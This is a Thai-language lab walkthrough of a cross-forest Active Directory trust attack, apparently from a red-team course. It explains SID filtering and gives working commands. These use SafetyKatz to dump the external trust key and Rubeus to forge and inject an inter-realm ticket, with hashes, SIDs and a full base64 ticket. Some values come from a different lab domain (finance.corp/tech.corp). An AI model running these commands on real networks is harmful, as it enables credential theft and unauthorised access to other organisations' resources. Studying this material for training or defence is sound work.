# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
.\Loader.exe -path .\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
.\Loader.exe -path .\Rubeus.exe -args "evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:finadmin /nowrap"
```


```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:163373571e6c3e09673010fd60accdf0 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```
ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

| Entry                        | ใช้เมื่อไหร่                                   |
| ---------------------------- | ---------------------------------------------- |
| **[In] dollarcorp→eurocorp** | ✅ ปลอมตั๋วไปโจมตี eurocorp (Obj.20)            |
| [Out] eurocorp→dollarcorp    | ถ้า eurocorp โจมตี dollarcorp กลับ             |
| [In-1]                       | key เก่า ไม่ใช้แล้ว                            |
| [In] dollarcorp→moneycorp    | ใช้สำหรับ Obj.18 (child→parent) คนละ objective |

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**


```powershell
.\Loader.exe -path .\Rubeus.exe -args asktgs /service:cifs/finance.corp /dc:tech-dc.tech.corp /ptt /ticket:doIFATCCBP2gAwIBBaEDAgEWooIECzCCBAdhggQDMIID/6ADAgEFoQsbCVRFQ0guQ09SUKIeMBygAwIBAqEVMBMbBmtyYnRndBsJdGVjaC5jb3Jwo4IDyTCCA8WgAwIBF6EDAgEDooIDtwSCA7MJuhcnqPqOaMtUWmV0fzrzXVM1/d1LQE3NBgxkBWbDKMHEcTGb672rCaOEyVmTzPzko+NJ9NpGlPET0GjjnIVx8LoiVRsBcQu+46n0lHw8ua/sNjdEbvOTCF2SJE1hWov4n37wRf+Q0te57P9iMffPS806yRM2mCgcTPgHx5rM8Hg28FcCseCqsgBZxzEnu+IQaO6nk6TGKFV+enoLGKf+nXFAKQFJHY9+DBJvLNQjlriP65rMvkOrDWmdk5Vg7ntO41vklwCo4KKd2f3mJsQ1ZPk7SBUEV//lmmO7NNafGRxshqPhAnZsqzSnfNiqM92hjVr6EqgZg2g/XrFyob05VBhiBVuQVrLiOsQW0K/EViGdDJzF1oRd/bt2A+TACCb+i9mW2a2HQGGVciX2adVYVChN64qVuEJ9lFN5GwJAFNyMH7+fH1eCp+dYZBshS7j8P1aCA24ViN4qwIFFASutQZHoZZs/8x57VjGyv5pnzs08XnQCzbPxLeVOF4GF+B7pIa6FdfRkqH8HBd0zaWZ4y8IHCXYv8S+lSC6iOmkVERIIRPBxkJLEsIML1bfbrnKKt1GfBXHhmewJsRHY0dJDUZSdcP5iiTlffhO0hYVaNzLSGKgps/yLY/sdYLjSMtYOnyaZDp+JXZGACBcFCs06jRaUkIChrXvCvfjFFYIOODU58iTzFh9VrGa9Wkc9vCptyRq1/PE1Eo60DidWpfHuMhJR9SoCG4OPt/IjX2tEdK2MvcE7JCH/fw4gpPMVI0PCncwpBeAlzN8GROQkjEb5NPZrAUAvigG6ZAkN0BGxZYEGNfXWmUqMmuZAFIxKa86ZvIQg3bSWNfoWfx5E3brI5m4zrB/bcKVP/Jfj2HbTEWp3qZcuDPl71xoU0lkCnTjIRzq4SKF0gk6xlcA/DVL4CjwhTlX8KuJQc2ddRMMDlqjdHPBlY8P+HxWccTlJEPzYGnzm8iwM/Z4KYlFZG7G2pmC5z+xXB2drZo5iZyCYowd/4G0WTW2togY+S7cdKU+xvgrDyuEzjh2LAA4uBDIw9X/sJEMD7dDjDuCR4Q7gLnwQHDyJs5i2g2tgLVTZJWc6lUwYmCS6tu3FWej8E7OkXlicHcHOmzrkdC5emCGnfB0W0NVZdGzoXheMlBQeaO6gAA8Nz434R5VN1SOy79FBHUGvNYm9o8IQQhTaxBr+ZhwmVYaUTANlV5dH37Zo74ZV/wETzRjLYSXoEK+T0+XTD/Cf81vfvW5QrUHnD3LPWfSLUqOB4TCB3qADAgEAooHWBIHTfYHQMIHNoIHKMIHHMIHEoBswGaADAgEXoRIEELOqQwQmAVS1QuWzVHl5/7ehCxsJVEVDSC5DT1JQohYwFKADAgEBoQ0wCxsJdGVjaGFkbWluowcDBQBAoAAApBEYDzIwMjYwOTIyMTA1MjM2WqURGA8yMDI2MDkyMjEwNTIzNlqmERgPMjAyNjA5MjIyMDUyMzZapxEYDzIwMjYwOTI5MTA1MjM2WqgLGwlURUNILkNPUlCpHjAcoAMCAQKhFTATGwZrcmJ0Z3QbCXRlY2guY29ycA==
```

```powershell
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?